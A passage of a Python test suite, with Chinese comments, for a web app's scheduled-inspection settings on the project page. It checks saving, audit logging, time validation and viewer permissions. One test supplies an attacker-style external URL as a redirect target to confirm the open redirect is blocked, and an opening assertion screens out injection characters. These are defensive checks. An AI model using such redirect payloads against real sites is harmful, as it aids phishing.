        assert not (set("'\"<>`\\") & set(argument)), repr(argument)


# ---------- 14. 项目页的「定时巡检」设置（与监控页同一份配置） ----------


SCHEDULE_URL = "/projects/%s/monitoring/schedule"


def _schedule_view(slug: str) -> dict:
    """直接读 DAO，绕开页面断言"配置真的落库了"。"""
    conn = db.connect(paths.db_file())
    try:
        return projects_dao.schedule_view(all_scope(), conn, slug)
    finally:
        conn.close()


def test_project_page_has_schedule_card(server_client, world):
    """项目页要能**配**也能**看**定时巡检：表单指向既有的写入端点，`next_target=project` 决定回跳。

    「一键巡检」是手动跑一次，这张卡是同一件事到点自动跑——用户口径"内容和一键巡检一样"。
    """
    _login_as(server_client, "alice", PASSWORD)      # alpha 的项目管理员（有 EDIT_PROJECT）
    page = _detail(server_client, world["alpha"])
    assert page.status_code == 200
    assert "定时巡检" in page.text
    assert 'action="/projects/%s/monitoring/schedule"' % world["alpha"] in page.text
    assert 'name="next_target" value="project"' in page.text
    # 只读状态区（在权限分支之外，viewer 也看得到）
    assert "上次定时巡检" in page.text
    assert "上次定时采集" in page.text


def _schedule_audits(slug: str) -> list[str]:
    conn = db.connect(paths.db_file())
    try:
        return [
            row["action"]
            for row in conn.execute(
                "SELECT action FROM audit_log WHERE project_id = ? ORDER BY id", (slug,)
            )
        ]
    finally:
        conn.close()


def test_project_page_schedule_post_saves_and_returns_to_project(server_client, world):
    """从项目页保存：配置真的落库、审计一条、303 回**项目页**（不是监控页）。"""
    _login_as(server_client, "alice", PASSWORD)
    slug = world["alpha"]
    response = server_client.post(
        SCHEDULE_URL % slug,
        data={
            "csrf_token": _csrf(server_client),
            "schedule_enabled": "1",
            "schedule_time": "06:30",
            "next_target": "project",
        },
        follow_redirects=False,
    )
    assert response.status_code == 303
    assert response.headers["location"] == f"/projects/{slug}?schedule=ok"

    view = _schedule_view(slug)
    assert view["enabled"] is True
    assert view["time"] == "06:30"
    assert "set_collect_schedule" in _schedule_audits(slug)


@pytest.mark.parametrize(
    "next_target", ["https://evil.example/x", "monitoring", "PROJECT", ""]
)
def test_schedule_redirect_target_is_a_closed_set(server_client, world, next_target):
    """回跳目标**只认 `project` 字面量**：其余（含外部 URL）一律回落到监控页。

    开放重定向的判据是"响应里绝不出现输入"——所以断言 Location **精确等于**监控页地址，
    而不是"不含 evil"（后者会被 `/monitoring?next=https://evil…` 这种形态骗过）。
    """
    _login_as(server_client, "alice", PASSWORD)
    slug = world["alpha"]
    data = {"csrf_token": _csrf(server_client), "schedule_enabled": "1", "schedule_time": "06:30"}
    if next_target:
        data["next_target"] = next_target
    response = server_client.post(SCHEDULE_URL % slug, data=data, follow_redirects=False)
    assert response.status_code == 303
    assert response.headers["location"] == f"/projects/{slug}/monitoring?schedule=ok"


def test_project_page_shows_schedule_result_messages(server_client, world):
    """`?schedule=ok` / `?schedule=bad` 各自给一句中文（闭集，未知值不显示任何提示）。"""
    _login_as(server_client, "alice", PASSWORD)
    slug = world["alpha"]
    ok = _detail(server_client, slug, params={"schedule": "ok"})
    assert "定时巡检配置已保存" in ok.text

    bad = _detail(server_client, slug, params={"schedule": "bad"})
    assert "HH:MM" in bad.text

    nothing = _detail(server_client, slug, params={"schedule": "whatever"})
    assert "定时巡检配置已保存" not in nothing.text
    assert "HH:MM" not in nothing.text


def test_project_page_schedule_post_rejects_bad_time(server_client, world):
    """坏时刻：303 回项目页带 `?schedule=bad`，且**不落库、不写审计**（与监控页同口径）。"""
    _login_as(server_client, "alice", PASSWORD)
    slug = world["alpha"]
    response = server_client.post(
        SCHEDULE_URL % slug,
        data={
            "csrf_token": _csrf(server_client),
            "schedule_enabled": "1",
            "schedule_time": "25:99",
            "next_target": "project",
        },
        follow_redirects=False,
    )
    assert response.status_code == 303
    assert response.headers["location"] == f"/projects/{slug}?schedule=bad"

    view = _schedule_view(slug)
    assert view["enabled"] is False, "坏时刻不准落库"
    assert view["time"] == "02:00", "坏时刻不准覆盖既有时刻"
    assert "set_collect_schedule" not in _schedule_audits(slug), "没发生的配置变更不该留审计"


def test_project_page_schedule_form_hidden_from_viewer(server_client, world):
    """viewer：项目页照常能看（状态区在权限分支之外），但**没有**可提交的表单。"""
    _login_as(server_client, "bob", PASSWORD)        # beta 的只读访客
    page = _detail(server_client, world["beta"])
    assert page.status_code == 200
    assert f"/projects/{world['beta']}/monitoring/schedule" not in page.text
    assert "上次定时巡检" in page.text
